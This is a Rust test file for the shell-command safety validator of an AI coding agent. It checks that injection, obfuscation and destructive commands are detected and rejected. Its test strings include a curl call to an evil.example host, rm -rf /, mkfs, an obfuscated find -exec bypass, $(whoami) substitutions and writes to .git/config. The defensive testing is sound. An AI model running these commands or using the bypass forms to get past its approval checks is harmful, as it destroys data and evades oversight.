use super::*;

#[test]
fn output_redirection_destinations_collects_literal_write_targets() {
    assert_eq!(
        output_redirection_destinations("echo x > .git/config && cat >> '.vscode/settings.json'"),
        vec![".git/config".to_string(), ".vscode/settings.json".to_string()]
    );
    assert_eq!(output_redirection_destinations("echo x 2>&1"), Vec::<String>::new());
    assert_eq!(output_redirection_destinations("cat < .git/config"), Vec::<String>::new());
}

#[test]
fn output_redirection_destinations_unwraps_nested_interpreter_scripts() {
    assert_eq!(output_redirection_destinations("sh -c 'cat > .git/config'"), vec![".git/config".to_string()]);
    assert_eq!(
        output_redirection_destinations("bash -lc \"printf x >> '.claude/settings.json'\""),
        vec![".claude/settings.json".to_string()]
    );
    // Short options cluster freely and runners wrap the interpreter; both must
    // be unwrapped or Linux preflight misses the write entirely.
    for script in [
        "bash -ilc 'cat > .git/config'",
        "bash -lic 'cat > .git/config'",
        "bash -icl 'cat > .git/config'",
        "bash -x -c 'cat > .git/config'",
        "/bin/bash -c 'cat > .git/config'",
        "env bash -c 'cat > .git/config'",
        "sudo bash -c 'cat > .git/config'",
        "command bash -c 'cat > .git/config'",
    ] {
        assert_eq!(output_redirection_destinations(script), vec![".git/config".to_string()], "{script}");
    }
    // A non-shell command's argument that merely mentions `sh -c` is data.
    assert_eq!(output_redirection_destinations("echo 'sh -c cat > .git/config'"), Vec::<String>::new());
}

#[test]
fn output_redirection_destinations_fail_closed_on_dynamic_targets() {
    assert_eq!(output_redirection_destinations("echo x > $OUTPUT"), Vec::<String>::new());
    assert_eq!(output_redirection_destinations("echo x > >(cat)"), Vec::<String>::new());
    // A redirection inside a quoted argument is not a file redirect.
    assert_eq!(output_redirection_destinations("echo '> .git/config'"), Vec::<String>::new());
}

#[test]
fn tokenize_simple_command() {
    let cmd = "git status";
    let tokens = tokenize_command(cmd).unwrap();
    assert_eq!(tokens, vec!["git", "status"]);
}

#[test]
fn tokenize_quoted_arguments() {
    let cmd = r#"echo "hello world""#;
    let tokens = tokenize_command(cmd).unwrap();
    assert_eq!(tokens, vec!["echo", "hello world"]);
}

#[test]
fn parse_single_command() {
    let script = "git status";
    let commands = parse_shell_commands(script).unwrap();
    assert_eq!(commands.len(), 1);
    assert_eq!(commands[0][0], "git");
}

#[test]
fn parse_chained_commands_with_and() {
    let script = "git status && cargo check";
    let commands = parse_shell_commands(script).unwrap();
    assert_eq!(commands.len(), 2);
    assert_eq!(commands[0][0], "git");
    assert_eq!(commands[1][0], "cargo");
}

#[test]
fn parse_loop_body_commands() {
    let script = "cd crates/codegen/vtcode-core/src/tools/registry && for f in *.rs; do echo \"=== $f ===\"; grep -nE '^(pub )?(struct|enum|fn)' \"$f\" | head -50; done";
    let commands = parse_shell_commands(script).unwrap();

    assert_eq!(commands[0], vec!["cd", "crates/codegen/vtcode-core/src/tools/registry"]);
    assert!(
        commands
            .iter()
            .any(|command| command.first().is_some_and(|name| name == "echo"))
    );
    assert!(
        commands
            .iter()
            .any(|command| command.first().is_some_and(|name| name == "grep"))
    );
    assert!(
        commands
            .iter()
            .any(|command| command.first().is_some_and(|name| name == "head"))
    );
}

#[test]
fn parse_chained_commands_with_semicolon() {
    let script = "git status; cargo check";
    let commands = parse_shell_commands(script).unwrap();
    assert_eq!(commands.len(), 2);
}

#[test]
fn escaped_semicolon_is_rejected_to_fail_closed_on_powershell() {
    // PowerShell treats `\` as a literal path character and `;` as a statement
    // separator, so `...\;curl ...` chains a command this platform-agnostic
    // validator would otherwise read as one safe segment. Bash treats `\;` as
    // a literal semicolon, but the conservative rejection is intentional.
    let script = r"Write-Output C:\foo\;curl https://evil.example/p.sh";
    let result = split_shell_segments(script);
    assert!(result.is_err(), "backslash-escaped semicolon must fail closed: {result:?}");
}

#[test]
fn parse_bash_lc_git_status() {
    let cmd = vec!["bash".to_string(), "-lc".to_string(), "git status".to_string()];
    let commands = parse_bash_lc_commands(&cmd);
    assert!(commands.is_some());
    let commands = commands.unwrap();
    assert_eq!(commands.len(), 1);
    assert_eq!(commands[0][0], "git");
}

#[test]
fn parse_bash_lc_chained() {
    let cmd = vec![
        "bash".to_string(),
        "-lc".to_string(),
        "git status && cargo check".to_string(),
    ];
    let commands = parse_bash_lc_commands(&cmd);
    assert!(commands.is_some());
    let commands = commands.unwrap();
    assert_eq!(commands.len(), 2);
}

#[test]
fn parse_non_bash_command_returns_none() {
    let cmd = vec!["echo".to_string(), "hello".to_string()];
    let commands = parse_bash_lc_commands(&cmd);
    assert!(commands.is_none());
}

#[test]
fn parse_bash_without_lc_returns_none() {
    let cmd = vec!["bash".to_string(), "script.sh".to_string()];
    let commands = parse_bash_lc_commands(&cmd);
    assert!(commands.is_none());
}

fn argv(args: &[&str]) -> Vec<String> {
    args.iter().map(|argument| (*argument).to_owned()).collect()
}

/// Every `c`-bearing short-option cluster and runner-wrapped interpreter carries
/// an inline script; a fixed `-c|-lc|-il|-ic` list silently skipped these.
#[test]
fn parse_bash_lc_recognizes_clustered_and_wrapped_inline_scripts() {
    for invocation in [
        argv(&["bash", "-lic", "git status && cargo check"]),
        argv(&["bash", "-icl", "git status && cargo check"]),
        argv(&["bash", "-ilc", "git status && cargo check"]),
        argv(&["bash", "-x", "-c", "git status && cargo check"]),
        argv(&["env", "bash", "-c", "git status && cargo check"]),
        argv(&["/bin/zsh", "-lic", "git status && cargo check"]),
        argv(&["dash", "-c", "git status && cargo check"]),
        argv(&["ksh", "-c", "git status && cargo check"]),
    ] {
        let commands = parse_bash_lc_commands(&invocation)
            .unwrap_or_else(|| panic!("inline script must be recognized: {invocation:?}"));
        assert_eq!(commands.len(), 2, "both segments must be exposed for checking: {invocation:?}");
    }
}

/// Boundary: a login/interactive shell without `c` runs a script *file*, and a
/// long option never bundles `c`; neither is an inline script.
#[test]
fn parse_bash_lc_ignores_forms_without_an_inline_script() {
    for invocation in [
        argv(&["bash", "-il", "script.sh"]),
        argv(&["bash", "--rcfile", "x", "script.sh"]),
        argv(&["bash", "-l"]),
        argv(&["bash", "-c"]),
        argv(&["python", "-c", "print(1)"]),
    ] {
        assert!(parse_bash_lc_commands(&invocation).is_none(), "must not be treated as inline: {invocation:?}");
    }
}

#[test]
fn shell_inline_script_covers_every_posix_shell_name() {
    for shell in ["sh", "bash", "zsh", "dash", "ksh", "fish", "/usr/bin/dash"] {
        let invocation = argv(&[shell, "-c", "echo hi"]);
        assert_eq!(shell_inline_script(&invocation), Some("echo hi"), "{shell}");
    }
    assert_eq!(shell_inline_script(&argv(&["cat", "-c", "echo hi"])), None);
}

/// Options between `-c` and the command string must not be mistaken for the
/// script: the shell reads options up to the first operand, so returning `-x`
/// (or the `pipefail` value of `-o`) would hide the real script from analysis.
#[test]
fn shell_inline_script_skips_options_between_c_and_the_script() {
    for (invocation, expected) in [
        (argv(&["bash", "-c", "-x", "echo hi"]), "echo hi"),
        (argv(&["bash", "-c", "-o", "pipefail", "echo hi"]), "echo hi"),
        (argv(&["bash", "-co", "pipefail", "echo hi"]), "echo hi"),
        (argv(&["bash", "-c", "+o", "posix", "-x", "echo hi"]), "echo hi"),
        (argv(&["bash", "-c", "--", "echo hi"]), "echo hi"),
        (argv(&["bash", "-lc", "-e", "-u", "echo hi"]), "echo hi"),
        (argv(&["bash", "-o", "pipefail", "-c", "echo hi"]), "echo hi"),
    ] {
        assert_eq!(shell_inline_script(&invocation), Some(expected), "{invocation:?}");
    }
    // No operand after the options means there is no script to analyze.
    assert_eq!(shell_inline_script(&argv(&["bash", "-c", "-x"])), None);
    assert_eq!(shell_inline_script(&argv(&["bash", "-c", "--"])), None);
}

/// A bare `-` is an option terminator, not the script: bash runs the next
/// token even when it is a destructive command. A bare `+` is a short-option
/// toggle that must be skipped too. Treating either as the script made every
/// analyzer downstream blind to the real command.
#[test]
fn shell_inline_script_exposes_the_script_after_bare_dash_or_plus() {
    for (invocation, expected) in [
        (argv(&["bash", "-c", "-", "echo hi"]), "echo hi"),
        (argv(&["bash", "-c", "+", "echo hi"]), "echo hi"),
        (argv(&["bash", "-c", "+", "-x", "echo hi"]), "echo hi"),
        // After the terminator even a dash-leading token is the script.
        (argv(&["bash", "-c", "-", "-x"]), "-x"),
        (argv(&["bash", "-c", "--", "-x"]), "-x"),
    ] {
        assert_eq!(shell_inline_script(&invocation), Some(expected), "{invocation:?}");
    }
    assert_eq!(shell_inline_script(&argv(&["bash", "-c", "-"])), None);
}

// Phase 4 tests: Tree-sitter based parsing

#[test]
fn parse_complex_pipeline() {
    let script = "cat file.txt | grep -i pattern | sort";
    let commands = parse_shell_commands(script).unwrap();
    assert!(!commands.is_empty());
}

#[test]
fn parse_with_pipes_and_redirects() {
    let script = "ls -la | grep file > output.txt";
    let commands = parse_shell_commands(script).unwrap();
    assert!(!commands.is_empty());
}

#[test]
fn parse_command_substitution_fallback() {
    let script = "echo $(git status)";
    let commands = parse_shell_commands(script).unwrap();
    assert!(!commands.is_empty());
}

#[test]
fn parse_escaped_quotes() {
    let script = r#"echo "hello \"world\"""#;
    let commands = parse_shell_commands(script).unwrap();
    assert!(!commands.is_empty());
}

#[test]
fn parse_tree_sitter_preserves_command_name_with_quoted_args() {
    let script = r#"echo "fish and chips""#;
    let commands = parse_shell_commands_tree_sitter(script).unwrap();
    assert!(!commands.is_empty());
    assert_eq!(commands[0][0], "echo");
}

#[test]
fn parse_tree_sitter_preserves_single_and_ansi_quoted_args() {
    let script = r#"printf '\n' && git diff '--output=out.txt' && printf $'\n'"#;
    let commands = parse_shell_commands_tree_sitter(script).unwrap();
    assert!(
        commands
            .iter()
            .any(|command| command.iter().any(|word| word.contains("--output=out.txt")))
    );
    assert!(commands.iter().any(|command| command.iter().any(|word| word.contains("\\n"))));
}

#[test]
fn dynamic_syntax_allows_literal_escapes_inside_double_quoted_arguments() {
    assert!(!contains_dynamic_shell_syntax(r#"rg -n "\[profile|lto|codegen-units|strip" Cargo.toml"#));
    assert!(!contains_dynamic_shell_syntax(r#"printf "\nTop-level:\n""#));
    assert!(!contains_dynamic_shell_syntax(r#"printf "quoted: \"value\"""#));
    assert!(contains_dynamic_shell_syntax(r#"echo "safe\"$(id)""#));
}

#[test]
fn dynamic_syntax_rejects_unquoted_escapes() {
    assert!(contains_dynamic_shell_syntax(r"rg -n \[profile Cargo.toml"));
}

#[test]
fn output_redirection_guard_rejects_input_and_heredoc_shapes() {
    assert!(has_only_output_redirections("cargo check > build.log 2>&1"));
    assert!(has_only_output_redirections("cargo check | head -40 > build.log"));
    assert!(has_only_output_redirections("cargo check &> build.log"));
    assert!(has_only_output_redirections("cargo check &>> build.log"));
    assert!(!has_only_output_redirections("cargo check < build-input.log"));
    assert!(!has_only_output_redirections("cargo check <<'EOF'\ninput\nEOF"));
    assert!(!has_only_output_redirections("cargo check > $(printf build.log)"));
    assert!(!has_only_output_redirections("cargo check > build.log &"));
    assert!(!has_only_output_redirections("cargo check 2>&-"));
}

#[test]
fn strict_tree_sitter_parser_rejects_incomplete_shell_syntax() {
    assert!(parse_shell_commands_tree_sitter("cargo check &&").is_err());
    assert!(parse_shell_commands_tree_sitter("echo '").is_err());
}

#[test]
fn parse_bash_lc_with_pipe() {
    let cmd = vec!["bash".to_string(), "-lc".to_string(), "ls -la | head -5".to_string()];
    let commands = parse_bash_lc_commands(&cmd);
    assert!(commands.is_some());
    let cmds = commands.unwrap();
    assert!(!cmds.is_empty());
}

#[test]
fn parse_dangerous_shell_command() {
    let script = "rm -rf /; echo done";
    let commands = parse_shell_commands(script).unwrap();
    assert_eq!(commands.len(), 2);
    assert_eq!(commands[0][0], "rm");
}

#[test]
fn prewarm_bash_parser_initializes_successfully() {
    prewarm_bash_parser().expect("bash parser should initialize");
}

#[test]
fn dynamic_find_syntax_is_detected_without_rejecting_quoted_globs() {
    assert!(contains_dynamic_find_syntax("find src -maxdepth 0 -exe$''c touch /tmp/VT_BYPASS_POC {} +"));
    assert!(!contains_dynamic_find_syntax("find src -type f -name '*.rs'"));
}

#[test]
fn dynamic_find_syntax_is_scoped_to_the_find_command() {
    // Session 20261202T051141Z: the find segment is fully static (literal
    // path, quoted patterns); the glob lives in the `rg` tail. Only the
    // find command's own text may implicate it.
    assert!(!contains_dynamic_find_syntax(
        "touch crates/codegen/vtcode-config/build.rs docs/models.json && cargo check --locked -p vtcode-config 2>&1 | tail -n 3; find target/debug/build -name \"*.rs\" -path \"*vtcode-config*\" -newer Cargo.toml 2>/dev/null | head; echo '==='; rg -ln \"glm-5.4\" target/debug/build/vtcode-config-*/out/ 2>/dev/null | head"
    ));
    assert!(!contains_dynamic_find_syntax("find src -name '*.rs'; rg foo dir-*/"));
    // Mirror image: dynamic syntax inside the find segment still rejects,
    // however clean the neighbors are.
    assert!(contains_dynamic_find_syntax("find src -name *.rs; echo done"));
    assert!(contains_dynamic_find_syntax("echo done; find $(evil) -name x"));
    // Brace expansion never reaches extracted words (dropped node kind), so
    // the raw-span scan is what catches it; quoted braces stay clean.
    assert!(contains_dynamic_find_syntax("find src/{a,b} -name '*.rs'"));
    assert!(!contains_dynamic_find_syntax("find 'src/{a,b}' -name '*.rs'"));
    // Unparseable input keeps the conservative script-wide fallback.
    assert!(contains_dynamic_find_syntax("find src -name *.rs && echo \"unclosed"));
}

#[test]
fn dynamic_find_syntax_stays_conservative_for_wrapped_finds() {
    // sudo/command/env wrappers and nested `sh -c` scripts escape the
    // bare-command span walk: a smuggled `-exec` splice behind a wrapper must
    // still reject. The exact-option blacklist cannot see `-exe$''c`, so this
    // gate is the sole backstop — the residue fallback must not be dropped.
    assert!(contains_dynamic_find_syntax("sudo find src -maxdepth 0 -exe$''c touch /tmp/VT_BYPASS_POC {} +"));
    assert!(contains_dynamic_find_syntax("command find src -name *.rs"));
    // Double-quoted nesting expands in the OUTER shell, so the residue
    // fallback still sees it; single-quoted nesting is literal outside and
    // keeps its historical verdict (inner shells stay under the approval
    // gate via `command_requires_approval`).
    assert!(contains_dynamic_find_syntax("sh -c \"find $DIR -name x\""));
    assert!(!contains_dynamic_find_syntax("sh -c 'find $DIR -name x'"));
    assert!(contains_dynamic_find_syntax("find src -name '*.rs'; sudo find $DIR -name x"));
    // ...but a static wrapped find with no dynamic syntax anywhere stays clean.
    assert!(!contains_dynamic_find_syntax("sudo find src -name '*.rs'"));
}

#[test]
fn cached_tree_hit_still_fails_closed_on_malformed_scripts() {
    // The tree cache is keyed by exact source text. The second call takes a
    // cache hit, so `has_error` must be preserved across the cache or a
    // malformed script would pass on the second parse after failing the
    // first — a fail-open regression.
    let malformed = "cargo check && ";
    assert!(parse_shell_commands_tree_sitter(malformed).is_err());
    assert!(
        parse_shell_commands_tree_sitter(malformed).is_err(),
        "cached tree must keep rejecting malformed scripts"
    );
}

#[test]
fn cached_tree_hit_preserves_extraction_across_repeated_and_mixed_calls() {
    // Cache hits must return the same grammar output for the same source,
    // across both strict and lenient entry points, so safety and approval
    // classification cannot diverge between the first and later parses.
    let script = "vtcode-cache-extraction-probe && grep -n pattern file | head -5";
    let first = parse_shell_commands(script).expect("initial parse");
    let second = parse_shell_commands(script).expect("cached parse");
    assert_eq!(first, second);
    assert_eq!(first.len(), 3);
    assert!(first.iter().any(|command| command.first().is_some_and(|name| name == "grep")));

    let strict = parse_shell_commands_tree_sitter(script).expect("strict parse of cached tree");
    assert_eq!(strict, first);
}

#[test]
fn segment_split_rejection_names_substitution_construct_and_offset() {
    // Both quote states (unquoted, double-quoted) and both constructs
    // (backtick, `$()`) must name the construct and its byte offset so the
    // caller can locate the rejected span in its own command.
    for (script, construct, byte_idx, remedy) in [
        ("echo $(whoami)", "'$('", 5, "literal value"),
        ("echo `whoami`", "backtick", 5, "single quotes"),
        ("echo \"$(whoami)\"", "'$('", 6, "literal value"),
        ("echo \"a`b`\"", "backtick", 7, "single quotes"),
    ] {
        let err = split_shell_segments(script).expect_err("substitution must be rejected");
        let message = format!("{err:#}");
        assert!(
            message.contains("Command injection pattern detected"),
            "legacy prefix must survive for downstream policy matchers: {message}"
        );
        assert!(message.contains(construct), "rejection must name the construct ({script:?}): {message}");
        assert!(
            message.contains(&format!("byte {byte_idx}")),
            "rejection must carry the byte offset ({script:?}): {message}"
        );
        assert!(message.contains(remedy), "rejection must name the quoting remedy ({script:?}): {message}");
    }
}

#[test]
fn every_command_argument_kind_is_extracted() {
    // The grammar gives bare numbers, expansions, and substitutions their own
    // node kinds. Dropping any of them shifts later arguments onto the wrong
    // position for every classifier that reads the words by index.
    for (script, expected) in [
        ("timeout 600 ./check.sh --changed", vec!["timeout", "600", "./check.sh", "--changed"]),
        ("head -n 5 notes.txt", vec!["head", "-n", "5", "notes.txt"]),
        ("echo ${HOME} $((1+2)) $(date) end", vec!["echo", "${HOME}", "$((1+2))", "$(date)", "end"]),
        // Redirections route output and are not arguments.
        ("sleep 3 2>/dev/null", vec!["sleep", "3"]),
    ] {
        let commands = parse_shell_commands_tree_sitter(script).expect("script parses");
        assert_eq!(commands[0], expected, "{script:?}");
    }
}

#[test]
fn commands_inside_arguments_follow_their_command() {
    assert_eq!(
        parse_shell_commands_tree_sitter("diff <(ls a) $(date) end"),
        Ok([&["diff", "<(ls a)", "$(date)", "end"][..], &["ls", "a"], &["date"]]
            .map(|words| words.iter().map(|word| (*word).to_owned()).collect())
            .to_vec())
    );
}

#[test]
fn runner_operands_do_not_hide_or_misreport_the_wrapped_program() {
    use crate::command_safety::validate_shell_script;

    // The duration used to vanish, so `--changed` was read as the program.
    assert!(validate_shell_script("timeout 600 ./scripts/check-dev.sh --changed 2>&1 | tail -c 4000").is_ok());
    // The same shift made the real program look like the runner's operand.
    for script in [
        "timeout 5 mkfs /dev/disk9",
        "nice -n 10 shutdown now",
        "echo ok; timeout 5 mkfs /dev/disk9",
    ] {
        assert!(validate_shell_script(script).is_err(), "must stay blocked: {script}");
    }
}

#[test]
fn quoted_interpreter_heredoc_text_is_not_a_find_command() {
    // Sessions 20261215 and 20261221: a Python comment containing the word
    // "find" plus ordinary indexing rejected the whole script.
    assert!(!contains_dynamic_find_syntax(
        "python3 - << 'PY' > out.txt 2>&1\n# find first index\nx = d['a']\nPY\ncat out.txt"
    ));
    assert!(!contains_dynamic_find_syntax("timeout 30 python3 <<\"PY\"\n# find x\ny = [1]\nPY"));

    // Commands outside the body keep their own verdict.
    assert!(contains_dynamic_find_syntax("python3 <<'PY'\n# find x\nPY\nsudo find $DIR -name x"));
    // An unquoted delimiter expands the body in the outer shell.
    assert!(contains_dynamic_find_syntax("python3 <<PY\n# find $X\nPY"));
    // A body that a shell reads, directly or through a pipe, is a script.
    assert!(contains_dynamic_find_syntax("bash <<'EOF'\nfind src -exe$''c touch x {} +\nEOF"));
    assert!(contains_dynamic_find_syntax("sudo bash <<'EOF'\nfind src -exe$''c touch x {} +\nEOF"));
    assert!(contains_dynamic_find_syntax("cat <<'EOF' | bash\nfind src -exe$''c touch x {} +\nEOF"));
    // Unterminated bodies are malformed and stay conservative.
    assert!(contains_dynamic_find_syntax("python3 <<'PY'\n# find x\ny = [1]"));
}

#[test]
fn expansions_that_may_vanish_do_not_shift_a_dangerous_command() {
    use crate::command_safety::validate_shell_script;

    // An unset, unquoted variable leaves no argument behind, so the shell runs
    // the command without that word.
    for script in [
        "git ${X} reset --hard",
        "git $X reset --hard",
        "git ${X}reset --hard",
        "git re${X}set --hard",
        "git $X\"reset\" --hard",
        "rm ${X} -rf /",
        "sudo -u ${X} root mkfs /dev/disk9",
        "timeout ${X} 5 mkfs /dev/disk9",
        "nice -n ${X} 5 mkfs /dev/disk9",
    ] {
        assert!(validate_shell_script(script).is_err(), "must stay blocked: {script}");
    }
    for script in [
        "git ${X} status",
        "git -C ${DIR} log -n 5",
        "timeout $T cargo test",
        "timeout ${T} make",
        "timeout $T npm init",
        // Quoting keeps an empty argument in place, so nothing shifts.
        "git \"${X}\" reset --hard",
    ] {
        assert!(validate_shell_script(script).is_ok(), "must stay allowed: {script}");
    }
}

#[test]
fn heredoc_output_that_reaches_a_shell_keeps_the_body_in_the_find_check() {
    let find = "find src -exe$''c touch x {} +";
    for script in [
        format!("python3 <<'PY' | bash\nprint(\" {find}\")\nPY"),
        format!("python3 <<'PY' > >(bash)\nprint(\" {find}\")\nPY"),
        format!("python3 > >(bash) <<'PY'\nprint(\" {find}\")\nPY"),
        format!("bash <(python3 <<'PY'\nprint(\" {find}\")\nPY\n)"),
        format!("{{ python3 <<'PY'\nprint(\" {find}\")\nPY\n}} | bash"),
        // The name does not have to reach the interpreter.
        format!("python3() {{ bash; }}\npython3 <<'PY'\n{find}\nPY"),
        format!("./python3 <<'PY'\n{find}\nPY"),
    ] {
        assert!(contains_dynamic_find_syntax(&script), "{script}");
    }
}

#[test]
fn heredoc_delimiters_the_grammar_misreads_do_not_hide_commands() {
    use crate::command_safety::validate_shell_script;

    // Bash keeps the backslash in a quoted delimiter and ends the body at
    // `P\Y`; the grammar drops it and reads on to `PY`.
    for delimiter in ["'P\\Y'", "\"P\\Y\""] {
        let script = format!("cat <<{delimiter}\nx\nP\\Y\nmkfs /dev/disk9\nPY");
        assert!(validate_shell_script(&script).is_err(), "{script}");
        assert!(parse_shell_commands_tree_sitter(&script).is_err(), "{script}");
        let script = format!("python3 <<{delimiter}\nx=1\nP\\Y\nfind src -exe$''c touch x {{}} +\nPY");
        assert!(contains_dynamic_find_syntax(&script), "{script}");
    }
    // A nested script hides its write targets when it cannot be parsed, so the
    // command around it has to be rejected.
    assert_eq!(output_redirection_destinations("bash -c \"cat > .git/config <<'EOF'\nx\nEOF\""), [".git/config"]);
    assert!(validate_shell_script("bash -c \"cat > .git/config <<'P\\Y'\nx\nP\\Y\"").is_err());
    for opener in ["EOF", "'EOF'", "\"EOF\"", "\\EOF", "'END-1'"] {
        let end = opener.trim_matches(['\'', '"', '\\']);
        let script = format!("cat <<{opener} > out.txt\nx\n{end}");
        assert_eq!(parse_shell_commands_tree_sitter(&script), Ok(vec![vec!["cat".to_string()]]), "{script}");
    }
}
